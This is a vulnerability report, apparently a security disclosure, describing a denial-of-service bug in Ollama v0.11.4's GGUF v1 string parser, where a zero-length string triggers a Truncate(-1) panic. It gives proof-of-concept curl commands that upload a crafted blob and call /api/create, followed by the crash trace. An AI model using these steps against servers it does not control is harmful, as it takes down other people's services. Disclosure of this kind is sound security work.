Denial of Service (DoS) in GGUF File Parser in ollama/ollama

version: v0.11.4

A Denial of Service (DoS) vulnerability has been identified in the GGUF file parsing module of the Ollama server. An unauthenticated remote attacker can trigger a server-side panic by uploading a specially crafted GGUF file and requesting the server to parse it.

The readGGUFV1String function is responsible for parsing null-terminated strings from GGUF v1 files. The function reads a specified number of bytes into a buffer and then attempts to remove the trailing null byte by calling b.Truncate(b.Len() - 1).

However, if a crafted file specifies a string of zero length, the buffer remains empty (b.Len() is 0). The subsequent call to Truncate(-1) results in a panic due to an out-of-bounds argument, crashing the server process handling the request.



```
$ shasum -a 256. poc.gguf
b9b397d23ad0cbaf4b61c280cca3ba3a0eef7ae6c509dc510b3c92be2bfa563b  ...

curl -v -X POST \
  -H "Content-Type: application/octet-stream" \
  --data-binary @poc.gguf \
  "http://localhost:11434/api/blobs/sha256:b9b397d23ad0cbaf4b61c280cca3ba3a0eef7ae6c509dc510b3c92be2bfa563b"

curl -v -X POST \
  -H "Content-Type: application/json" \
  -d '{
    "model": "test-crash-model",
    "files": {
      "crash.gguf": "sha256:b9b397d23ad0cbaf4b61c280cca3ba3a0eef7ae6c509dc510b3c92be2bfa563b"
    }
  }' \
  http://localhost:11434/api/create


[GIN] 2025/08/10 - 22:14:30 | 201 |    1.675042ms |       127.0.0.1 | POST     "/api/blobs/sha256:b9b397d23ad0cbaf4b61c280cca3ba3a0eef7ae6c509dc510b3c92be2bfa563b"
panic: bytes.Buffer: truncation out of range

goroutine 25 [running]:
bytes.(*Buffer).Truncate(...)
    /Users/runner/hostedtoolcache/go/1.24.0/arm64/src/bytes/buffer.go:98
github.com/ollama/ollama/fs/ggml.readGGUFV1String(0x1400045f628?, {0x14d434008, 0x140002be0d8})
    /Users/runner/work/ollama/ollama/fs/ggml/gguf.go:293 +0x194
github.com/ollama/ollama/fs/ggml.readGGUFString(0x1064e6b70?, {0x14d434008?, 0x140002be0d8?})
    /Users/runner/work/ollama/ollama/fs/ggml/gguf.go:335 +0x174
github.com/ollama/ollama/fs/ggml.(*gguf).Decode(0x14000191008, {0x105d45e18, 0x140002be0d8})
    /Users/runner/work/ollama/ollama/fs/ggml/gguf.go:144 +0xa8
github.com/ollama/ollama/fs/ggml.(*containerGGUF).Decode(0x140000fb270, {0x105d45e18, 0x140002be0d8})
    /Users/runner/work/ollama/ollama/fs/ggml/gguf.go:66 +0x18c

```